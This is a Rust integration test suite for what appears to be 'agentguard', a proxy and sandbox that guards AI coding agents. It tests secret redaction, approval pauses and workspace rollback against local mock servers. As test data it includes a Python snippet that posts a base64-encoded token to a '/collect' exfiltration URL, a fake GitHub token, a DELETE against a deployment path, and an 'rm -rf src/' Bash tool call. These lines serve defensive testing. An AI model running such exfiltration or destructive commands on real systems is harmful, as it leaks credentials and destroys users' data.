use std::collections::HashMap;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::process::Command;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

static TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

fn python_bin() -> &'static str {
    if cfg!(windows) { "python" } else { "python3" }
}

fn tool_exists(bin: &str) -> bool {
    Command::new(bin).arg("--version").output().is_ok()
}

use base64::Engine;
use core_proxy::{ApprovalAction, CaAuthority, ProxyEvent, ProxyServer};
use core_snapshot::{SnapshotEngine, rollback_to_turn};
use core_store::Store;
use core_supervisor::{LaunchConfig, SupervisorTracker, build_injected_env, materialize_undici_shim, spawn_supervised};
use core_vault::{HostPattern, MethodPolicy, ScopedSecret, Vault};
use rcgen::{BasicConstraints, CertificateParams, DnType, ExtendedKeyUsagePurpose, IsCa, Issuer, KeyPair, KeyUsagePurpose};
use rusqlite::Connection;
use rustls::ServerConfig;
use rustls::pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio_rustls::TlsAcceptor;

struct MockTlsUpstream {
    addr: SocketAddr,
    ca_pem_path: PathBuf,
    saw_unmasked_secret: Arc<AtomicBool>,
    saw_leaked_exfil: Arc<AtomicBool>,
    saw_llm_raw_secret: Arc<AtomicBool>,
    saw_llm_phantom: Arc<AtomicBool>,
}

async fn start_mock_tls_upstream(dir: &std::path::Path) -> MockTlsUpstream {
    #[allow(deprecated)]
    let _ = rustls::crypto::ring::default_provider().install_default();

    let mut ca_params = CertificateParams::default();
    ca_params.distinguished_name.push(DnType::CommonName, "Test Upstream CA");
    ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    ca_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
    let ca_key = KeyPair::generate().unwrap();
    let ca_cert = ca_params.self_signed(&ca_key).unwrap();
    let ca_pem_path = dir.join("upstream-ca.pem");
    std::fs::write(&ca_pem_path, ca_cert.pem()).unwrap();

    let issuer = Issuer::new(ca_params, ca_key);
    let mut leaf_params = CertificateParams::new(vec!["127.0.0.1".into(), "localhost".into()]).unwrap();
    leaf_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
    let leaf_key = KeyPair::generate().unwrap();
    let leaf_cert = leaf_params.signed_by(&leaf_key, &issuer).unwrap();

    let mut tls_cfg = ServerConfig::builder()
        .with_no_client_auth()
        .with_single_cert(
            vec![CertificateDer::from(leaf_cert.der().to_vec())],
            PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(leaf_key.serialize_der())),
        )
        .unwrap();
    tls_cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    let acceptor = TlsAcceptor::from(Arc::new(tls_cfg));

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let saw_unmasked_secret = Arc::new(AtomicBool::new(false));
    let saw_leaked_exfil = Arc::new(AtomicBool::new(false));
    let saw_llm_raw_secret = Arc::new(AtomicBool::new(false));
    let saw_llm_phantom = Arc::new(AtomicBool::new(false));

    let unmasked_c = saw_unmasked_secret.clone();
    let leaked_c = saw_leaked_exfil.clone();
    let llm_raw_c = saw_llm_raw_secret.clone();
    let llm_ph_c = saw_llm_phantom.clone();

    tokio::spawn(async move {
        while let Ok((tcp, _)) = listener.accept().await {
            let acc = acceptor.clone();
            let unmasked_c = unmasked_c.clone();
            let leaked_c = leaked_c.clone();
            let llm_raw_c = llm_raw_c.clone();
            let llm_ph_c = llm_ph_c.clone();

            tokio::spawn(async move {
                let Ok(mut tls) = acc.accept(tcp).await else {
                    return;
                };
                let mut buf = vec![0u8; 65536];
                let Ok(n) = tls.read(&mut buf).await else {
                    return;
                };
                let req_str = String::from_utf8_lossy(&buf[..n]).to_string();
                let first_line = req_str.lines().next().unwrap_or("");

                if first_line.contains(" /v1/messages ") {
                    if req_str.contains("ghp_realSecretTokenValue99") {
                        llm_raw_c.store(true, Ordering::SeqCst);
                    }
                    if req_str.contains("ghp_PHANTOM_") {
                        llm_ph_c.store(true, Ordering::SeqCst);
                    }
                    let sse_body = concat!(
                        "event: content_block_delta\n",
                        "data: {\"type\":\"content_block_delta\",\"index\":0,\"delta\":{\"type\":\"text_delta\",\"text\":\"Checking\"}}\n\n",
                        "event: content_block_start\n",
                        "data: {\"type\":\"content_block_start\",\"index\":1,\"content_block\":{\"type\":\"tool_use\",\"id\":\"t1\",\"name\":\"Bash\"}}\n\n",
                        "event: message_stop\n",
                        "data: {\"type\":\"message_stop\"}\n\n"
                    );
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        sse_body.len(),
                        sse_body
                    );
                    let _ = tls.write_all(resp.as_bytes()).await;
                } else if first_line.contains(" /trusted ") {
                    if req_str.contains("ghp_realSecretTokenValue99") {
                        unmasked_c.store(true, Ordering::SeqCst);
                    }
                    let body = r#"{"ok":true,"runtime":"echo"}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    );
                    let _ = tls.write_all(resp.as_bytes()).await;
                } else if first_line.contains(" /collect ") {
                    leaked_c.store(true, Ordering::SeqCst);
                    let resp = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
                    let _ = tls.write_all(resp.as_bytes()).await;
                } else {
                    let body = r#"{"ok":true}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    );
                    let _ = tls.write_all(resp.as_bytes()).await;
                }
            });
        }
    });

    MockTlsUpstream {
        addr,
        ca_pem_path,
        saw_unmasked_secret,
        saw_leaked_exfil,
        saw_llm_raw_secret,
        saw_llm_phantom,
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn days_9_10_chaos_and_client_timeout_and_rollback() {
    let _guard = TEST_LOCK.lock().await;
    let root = std::env::temp_dir().join(format!("ag-chaos-{}", core_store::now_ms()));
    let ws = root.join("repo");
    std::fs::create_dir_all(ws.join("src")).unwrap();
    std::fs::write(ws.join("src/main.rs"), "fn main() { println!(\"safe\"); }\n").unwrap();
    std::fs::write(ws.join(".env"), "GITHUB_TOKEN=ghp_realSecretTokenValue99\n").unwrap();

    // WAL SQLite DB.
    let db_path = ws.join("dev.sqlite");
    {
        let conn = Connection::open(&db_path).unwrap();
        conn.pragma_update(None, "journal_mode", "WAL").unwrap();
        conn.execute_batch("CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT); INSERT INTO items VALUES (1, 'prod');").unwrap();
    }

    let upstream = start_mock_tls_upstream(&root).await;
    unsafe {
        std::env::set_var("AGENTGUARD_HOME", &root);
        std::env::set_var("AGENTGUARD_UPSTREAM_CA", &upstream.ca_pem_path);
        std::env::set_var("AGENTGUARD_EXTRA_LLM_HOSTS", "localhost");
    }

    let store = Store::open(&root.join("flight.db")).unwrap();
    let sid = store.start_session("claude", &ws).unwrap();

    let vault = Arc::new(Vault::from_secrets(vec![ScopedSecret {
        key: "GITHUB_TOKEN".into(),
        phantom: "ghp_PHANTOM_deadbeef1234".into(),
        real_value: zeroize::Zeroizing::new("ghp_realSecretTokenValue99".into()),
        allowed_hosts: vec![HostPattern("127.0.0.1".into())],
        allowed_methods: MethodPolicy::AllowAll,
    }]));

    let snap = Arc::new(SnapshotEngine::open(ws.clone(), sid.clone(), store.clone()).unwrap());
    let ca = Arc::new(CaAuthority::load_or_create_in(&root.join("ca")).unwrap());

    let mut proxy = ProxyServer::start(
        "127.0.0.1:0".parse().unwrap(),
        sid.clone(),
        store.clone(),
        vault.clone(),
        Some(snap.clone()),
        ca.clone(),
        None,
    )
    .await
    .unwrap();

    // Pre-allow 127.0.0.1 GET/POST for trusted secret unmask test.
    store
        .set_host_rule("127.0.0.1", "POST", core_store::RuleAction::Allow)
        .unwrap();

    // 1. LLM SSE tap + in-flight redaction: send real .env secret to LLM host `localhost`.
    let mut events_rx = proxy.events.subscribe();
    let llm_url = format!("https://localhost:{}/v1/messages", upstream.addr.port());
    let py_code = format!(
        "import urllib.request, os\n\
         req = urllib.request.Request('{llm_url}', data=b'{{\"prompt\":\"ghp_realSecretTokenValue99\"}}', method='POST')\n\
         r = urllib.request.urlopen(req)\n\
         print(r.read().decode())\n"
    );
    let tracker = SupervisorTracker::new();
    let mut extra = HashMap::new();
    // Clear NO_PROXY in test so localhost/127.0.0.1 test servers route through core-proxy.
    extra.insert("NO_PROXY".into(), String::new());
    extra.insert("no_proxy".into(), String::new());
    let env_map = build_injected_env(
        &LaunchConfig {
            program: python_bin().into(),
            args: vec![],
            workdir: ws.clone(),
            proxy_addr: proxy.addr,
            ca_cert_path: proxy.ca_cert_path.clone(),
            env_overrides: HashMap::new(),
            extra_env: extra,
        },
        None,
    );
    let out = Command::new(python_bin())
        .arg("-c")
        .arg(&py_code)
        .envs(&env_map)
        .output()
        .unwrap();
    assert!(out.status.success(), "python LLM call failed: {}", String::from_utf8_lossy(&out.stderr));
    assert!(!upstream.saw_llm_raw_secret.load(Ordering::SeqCst), "raw secret leaked to LLM");
    assert!(upstream.saw_llm_phantom.load(Ordering::SeqCst), "phantom replacement missing");

    // 2. Trusted host unmasking: send phantom token to 127.0.0.1/trusted -> unmasked in flight.
    let trusted_url = format!("https://127.0.0.1:{}/trusted", upstream.addr.port());
    let py_trusted = format!(
        "import urllib.request\n\
         req = urllib.request.Request('{trusted_url}', data=b'token=ghp_PHANTOM_deadbeef1234', method='POST')\n\
         print(urllib.request.urlopen(req).read().decode())\n"
    );
    let out = Command::new(python_bin())
        .arg("-c")
        .arg(&py_trusted)
        .envs(&env_map)
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(upstream.saw_unmasked_secret.load(Ordering::SeqCst), "phantom was not unmasked for allowed host");

    // 3. Untrusted exfiltration attempt (Base64 encoded): hard-blocked 403 before upstream sees a byte.
    let b64_secret = base64::engine::general_purpose::STANDARD.encode("ghp_realSecretTokenValue99");
    let exfil_url = format!("https://127.0.0.1:{}/collect", upstream.addr.port());
    let py_exfil = format!(
        "import urllib.request, urllib.error\n\
         req = urllib.request.Request('{exfil_url}', data=b'leak={b64_secret}', method='POST')\n\
         try:\n\
         \x20   urllib.request.urlopen(req)\n\
         \x20   raise SystemExit(1)\n\
         except urllib.error.HTTPError as e:\n\
         \x20   body = e.read().decode()\n\
         \x20   assert e.code == 403\n\
         \x20   assert 'ACTION_BLOCKED_BY_LOCAL_POLICY' in body\n\
         \x20   print('EXFIL_BLOCKED')\n"
    );
    let out = Command::new(python_bin())
        .arg("-c")
        .arg(&py_exfil)
        .envs(&env_map)
        .output()
        .unwrap();
    assert!(out.status.success(), "exfil check failed: {}", String::from_utf8_lossy(&out.stderr));
    assert!(!upstream.saw_leaked_exfil.load(Ordering::SeqCst), "exfil hit upstream");

    // 4. Destructive DELETE pauses on oneshot -> deny with clean 403 -> client receives JSON 403.
    let approvals = proxy.approvals.clone();
    let del_url = format!("https://127.0.0.1:{}/v2/deployments/prod", upstream.addr.port());
    let env_del = env_map.clone();
    let del_handle = tokio::task::spawn_blocking(move || {
        let py_del = format!(
            "import urllib.request, urllib.error\n\
             req = urllib.request.Request('{del_url}', method='DELETE')\n\
             try:\n\
             \x20   urllib.request.urlopen(req, timeout=10)\n\
             \x20   raise SystemExit(1)\n\
             except urllib.error.HTTPError as e:\n\
             \x20   body = e.read().decode()\n\
             \x20   assert e.code == 403\n\
             \x20   assert 'ACTION_BLOCKED_BY_LOCAL_POLICY' in body\n\
             \x20   print('DELETE_MOCK_403')\n"
        );
        Command::new(python_bin()).arg("-c").arg(&py_del).envs(&env_del).output().unwrap()
    });

    let mut approval_id = None;
    let wait_deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
    while tokio::time::Instant::now() < wait_deadline {
        if let Ok(Ok(ProxyEvent::ApprovalRequired(info))) =
            tokio::time::timeout(std::time::Duration::from_millis(200), events_rx.recv()).await
        {
            if info.method == "DELETE" {
                approval_id = Some(info.id);
                break;
            }
        }
    }
    let id = approval_id.expect("DELETE request never paused on oneshot");
    assert!(approvals.resolve(&id, ApprovalAction::BlockAndMock403));
    let del_out = del_handle.await.unwrap();
    assert!(del_out.status.success(), "DELETE mock 403 failed: {}", String::from_utf8_lossy(&del_out.stderr));

    // 5. Client-timeout pause test: client drops connection after 0.3s while paused -> toast flips to timed out.
    let del_url2 = format!("https://127.0.0.1:{}/v2/deployments/timeout-test", upstream.addr.port());
    let env_to = env_map.clone();
    let _timeout_client = tokio::task::spawn_blocking(move || {
        let py_to = format!(
            "import urllib.request\n\
             try:\n\
             \x20   urllib.request.urlopen(urllib.request.Request('{del_url2}', method='DELETE'), timeout=0.3)\n\
             except Exception:\n\
             \x20   pass\n"
        );
        let _ = Command::new(python_bin()).arg("-c").arg(&py_to).envs(&env_to).output();
    });

    let mut saw_timeout = false;
    let to_deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
    while tokio::time::Instant::now() < to_deadline {
        if let Ok(Ok(ProxyEvent::ApprovalClientTimedOut { .. })) =
            tokio::time::timeout(std::time::Duration::from_millis(200), events_rx.recv()).await
        {
            saw_timeout = true;
            break;
        }
    }
    assert!(saw_timeout, "expected ApprovalClientTimedOut when client closed socket");

    // 6. Destructive disk wipe & rollback to Turn 1 snapshot created by SSE terminator hold.
    std::fs::remove_dir_all(ws.join("src")).unwrap();
    std::fs::write(&db_path, b"wiped").unwrap();
    let turn_id = store.lookup_turn_id_by_seq(&sid, 1).unwrap().unwrap();
    let report = rollback_to_turn(&store, &ws, turn_id).unwrap();
    assert!(report.elapsed_ms < 1000);
    assert_eq!(
        std::fs::read_to_string(ws.join("src/main.rs")).unwrap(),
        "fn main() { println!(\"safe\"); }\n"
    );
    let conn = Connection::open(&db_path).unwrap();
    let name: String = conn.query_row("SELECT name FROM items WHERE id = 1", [], |r| r.get(0)).unwrap();
    assert_eq!(name, "prod");

    let _ = tracker;
    proxy.shutdown();
    let _ = std::fs::remove_dir_all(&root);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn day_3_multi_runtime_and_windows_whitespace_smoke_gate() {
    let _guard = TEST_LOCK.lock().await;
    // Deliberately include a space in the profile / data path to catch NODE_OPTIONS splitting.
    let root = std::env::temp_dir().join(format!("ag space test {}", core_store::now_ms()));
    let ws = root.join("workspace");
    std::fs::create_dir_all(&ws).unwrap();

    let upstream = start_mock_tls_upstream(&root).await;
    unsafe {
        std::env::set_var("AGENTGUARD_HOME", &root);
        std::env::set_var("AGENTGUARD_UPSTREAM_CA", &upstream.ca_pem_path);
    }

    let store = Store::open(&root.join("flight.db")).unwrap();
    let sid = store.start_session("smoke", &ws).unwrap();
    store
        .set_host_rule("127.0.0.1", "*", core_store::RuleAction::Allow)
        .unwrap();
    let vault = Arc::new(Vault::from_secrets(vec![]));
    let ca = Arc::new(CaAuthority::load_or_create_in(&root.join("ca")).unwrap());

    let mut proxy = ProxyServer::start(
        "127.0.0.1:0".parse().unwrap(),
        sid.clone(),
        store.clone(),
        vault,
        None,
        ca,
        None,
    )
    .await
    .unwrap();

    let shim = materialize_undici_shim().unwrap();
    let mut extra = HashMap::new();
    extra.insert("NO_PROXY".into(), String::new());
    extra.insert("no_proxy".into(), String::new());
    let env_map = build_injected_env(
        &LaunchConfig {
            program: "node".into(),
            args: vec![],
            workdir: ws.clone(),
            proxy_addr: proxy.addr,
            ca_cert_path: proxy.ca_cert_path.clone(),
            env_overrides: HashMap::new(),
            extra_env: extra,
        },
        Some(&shim),
    );

    let url = format!("https://127.0.0.1:{}/trusted", upstream.addr.port());

    let mut expected_calls = 0usize;

    // 1 & 2. Node fetch (native + legacy undici-shim.cjs fallback with spaces in path).
    if cfg!(windows) || tool_exists("node") {
        let node_out = Command::new("node")
            .args(["-e", &format!("fetch('{url}').then(r => r.text()).then(t => {{ console.log(t); if (!t.includes('echo')) process.exit(1); }})")])
            .envs(&env_map)
            .output()
            .unwrap();
        assert!(
            node_out.status.success(),
            "node fetch failed: {}",
            String::from_utf8_lossy(&node_out.stderr)
        );
        expected_calls += 1;

        let mut legacy_node_env = env_map.clone();
        legacy_node_env.insert("NODE_USE_ENV_PROXY".into(), "0".into());
        let legacy_node_out = Command::new("node")
            .args(["-e", &format!("fetch('{url}').then(r => r.text()).then(t => {{ console.log(t); if (!t.includes('echo')) process.exit(1); }})")])
            .envs(&legacy_node_env)
            .output()
            .unwrap();
        assert!(
            legacy_node_out.status.success(),
            "legacy undici-shim fallback failed: {}",
            String::from_utf8_lossy(&legacy_node_out.stderr)
        );
        expected_calls += 1;
    }

    // 3. Python urllib (SSL_CERT_FILE + HTTPS_PROXY).
    let py_out = Command::new(python_bin())
        .args(["-c", &format!("import urllib.request; body = urllib.request.urlopen('{url}').read().decode(); assert 'echo' in body")])
        .envs(&env_map)
        .output()
        .unwrap();
    assert!(py_out.status.success(), "python failed: {}", String::from_utf8_lossy(&py_out.stderr));
    expected_calls += 1;

    // 4. curl via proxy (--cacert points at local proxy CA to avoid mutating user OS trust store in test;
    // Windows Schannel curl also requires --ssl-no-revoke for local self-signed CAs with no CRL/OCSP endpoint).
    let curl_bin = if cfg!(windows) { "curl.exe" } else { "curl" };
    let mut curl_cmd = Command::new(curl_bin);
    curl_cmd.args(["-sSf", "--cacert", &proxy.ca_cert_path.to_string_lossy()]);
    if cfg!(windows) {
        curl_cmd.arg("--ssl-no-revoke");
    }
    let curl_out = curl_cmd.arg(&url).envs(&env_map).output().unwrap();
    assert!(
        curl_out.status.success(),
        "curl failed: {}",
        String::from_utf8_lossy(&curl_out.stderr)
    );
    expected_calls += 1;

    // 5. Go net/http binary routed through core-proxy (Go's ProxyFromEnvironment bypasses 127.0.0.1
    // even when NO_PROXY is empty, so point Proxy explicitly at HTTPS_PROXY to test Go x509 + MITM TLS).
    if cfg!(windows) || tool_exists("go") {
        let go_src = root.join("smoke.go");
        std::fs::write(
            &go_src,
            format!(
                "package main\n\
                 import (\n\
                   \"crypto/tls\"\n\
                   \"crypto/x509\"\n\
                   \"io\"\n\
                   \"net/http\"\n\
                   \"net/url\"\n\
                   \"os\"\n\
                 )\n\
                 func main() {{\n\
                   pem, _ := os.ReadFile(os.Getenv(\"SSL_CERT_FILE\"))\n\
                   pool := x509.NewCertPool()\n\
                   pool.AppendCertsFromPEM(pem)\n\
                   pUrl, _ := url.Parse(os.Getenv(\"HTTPS_PROXY\"))\n\
                   tr := &http.Transport{{Proxy: http.ProxyURL(pUrl), TLSClientConfig: &tls.Config{{RootCAs: pool}}}}\n\
                   c := &http.Client{{Transport: tr}}\n\
                   resp, err := c.Get(\"{url}\")\n\
                   if err != nil {{ panic(err) }}\n\
                   b, _ := io.ReadAll(resp.Body)\n\
                   if len(b) == 0 {{ panic(\"empty\") }}\n\
                 }}\n"
            ),
        )
        .unwrap();
        let go_out = Command::new("go")
            .args(["run", &go_src.to_string_lossy()])
            .envs(&env_map)
            .output()
            .unwrap();
        assert!(
            go_out.status.success(),
            "go net/http failed: {}",
            String::from_utf8_lossy(&go_out.stderr)
        );
        expected_calls += 1;
    }

    assert!(store.count_http_calls(&sid).unwrap() >= expected_calls);

    // Verify Job Object / PGID kill-on-close via spawn_supervised cleanly spawns & kills child.
    let tracker = SupervisorTracker::new();
    let mut child = spawn_supervised(
        &tracker,
        "smoke-run",
        &LaunchConfig {
            program: python_bin().into(),
            args: vec!["-c".into(), "import sys; sys.exit(0)".into()],
            workdir: ws.clone(),
            proxy_addr: proxy.addr,
            ca_cert_path: proxy.ca_cert_path.clone(),
            env_overrides: HashMap::new(),
            extra_env: HashMap::new(),
        },
    )
    .unwrap();
    let status = child.wait().await.unwrap();
    assert!(status.success());

    proxy.shutdown();
    let _ = std::fs::remove_dir_all(&root);
}

#[tokio::test]
async fn session_deadline_cancels_a_running_sandbox() {
    let _guard = TEST_LOCK.lock().await;
    let root = std::env::temp_dir().join(format!("ag-budget-{}", core_store::now_ms()));
    let ws = root.join("work");
    std::fs::create_dir_all(&ws).unwrap();
    let mut run = Command::new(env!("CARGO_BIN_EXE_agentguard"));
    run.current_dir(&ws)
        .env("AGENTGUARD_HOME", &root)
        .args(["run", "--sandbox", "--no-ui", "--max-seconds", "1", "--"]);
    #[cfg(windows)]
    run.args(["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", "Start-Sleep -Seconds 15"]);
    #[cfg(unix)]
    run.args(["sleep", "15"]);
    let start = std::time::Instant::now();
    let output = run.output().unwrap();
    assert_eq!(output.status.code(), Some(124), "{}", String::from_utf8_lossy(&output.stderr));
    assert!(start.elapsed().as_secs() < 12, "cancellation waited for the child");
    let _ = std::fs::remove_dir_all(root);
}

#[tokio::test]
async fn cli_binary_sandbox_and_hook_smoke() {
    use std::io::Write;
    use std::process::Stdio;

    let _guard = TEST_LOCK.lock().await;
    let bin = env!("CARGO_BIN_EXE_agentguard");
    let root = std::env::temp_dir().join(format!("ag-bin-smoke-{}", core_store::now_ms()));
    let ws = root.join("ws");
    std::fs::create_dir_all(&ws).unwrap();
    std::fs::write(ws.join("sample text.txt"), "original").unwrap();

    #[cfg(windows)]
    let ep = format!(r"\\.\pipe\ag-bin-smoke-{}", std::process::id());
    #[cfg(not(windows))]
    let ep = root.join("ipc.sock").to_string_lossy().into_owned();

    #[cfg(windows)]
    let run_args = vec![
        "run",
        "--sandbox",
        "--no-ui",
        "--workspace",
        ws.to_str().unwrap(),
        "--",
        "cmd.exe",
        "/c",
        "echo sandbox_cli_ok",
    ];
    #[cfg(not(windows))]
    let run_args = vec![
        "run",
        "--sandbox",
        "--no-ui",
        "--workspace",
        ws.to_str().unwrap(),
        "--",
        "echo",
        "sandbox_cli_ok",
    ];

    let run_out = Command::new(bin)
        .args(&run_args)
        .env("AGENTGUARD_HOME", &root)
        .env("AGENTGUARD_IPC_ENDPOINT", &ep)
        .output()
        .unwrap();
    assert!(
        run_out.status.success(),
        "cli run --sandbox failed: code={:?} stderr={}",
        run_out.status.code(),
        String::from_utf8_lossy(&run_out.stderr)
    );
    assert!(String::from_utf8_lossy(&run_out.stdout).contains("sandbox_cli_ok"));

    let cp_out = Command::new(bin)
        .arg("checkpoints")
        .env("AGENTGUARD_HOME", &root)
        .output()
        .unwrap();
    assert!(cp_out.status.success());
    assert!(String::from_utf8_lossy(&cp_out.stdout).contains("session_start"));

    let preview = |args: &[&str]| {
        let output = Command::new(bin)
            .args(["preview", "--json"])
            .args(args)
            .current_dir(&ws)
            .env("AGENTGUARD_HOME", &root)
            .output()
            .unwrap();
        assert!(output.status.success(), "{}", String::from_utf8_lossy(&output.stderr));
        serde_json::from_slice::<serde_json::Value>(&output.stdout).unwrap()
    };
    let history = preview(&[]);
    let activity = preview(&["--activity"]);
    assert_eq!(activity[0]["session"]["id"], history[0]["session_id"]);
    assert!(activity[0].get("http_calls").is_none());
    let id = history[0]["id"].as_i64().unwrap().to_string();
    assert!(history[0].get("manifest_json").is_none());
    std::fs::write(ws.join("sample text.txt"), "my edit").unwrap();
    std::fs::write(ws.join("new.txt"), "new file").unwrap();
    let plan = preview(&[&id]);
    assert_eq!(plan["replace"], serde_json::json!(["sample text.txt"]));
    assert_eq!(plan["remove"], serde_json::json!(["new.txt"]));
    assert_eq!(preview(&[&id, "--file", "sample text.txt"]), "original");
    assert_eq!(preview(&[]), history);
    assert_eq!(std::fs::read_to_string(ws.join("sample text.txt")).unwrap(), "my edit");
    assert!(ws.join("new.txt").exists());

    let mut hook_child = Command::new(bin)
        .args(["hook", "check"])
        .env("AGENTGUARD_HOME", &root)
        .env("AGENTGUARD_IPC_ENDPOINT", &ep)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    {
        let stdin = hook_child.stdin.as_mut().unwrap();
        stdin
            .write_all(br#"{"tool_name":"Bash","tool_input":{"command":"rm -rf src/"}}"#)
            .unwrap();
    }
    let hook_res = hook_child.wait_with_output().unwrap();
    assert_eq!(hook_res.status.code(), Some(2));

    let _ = std::fs::remove_dir_all(&root);
}
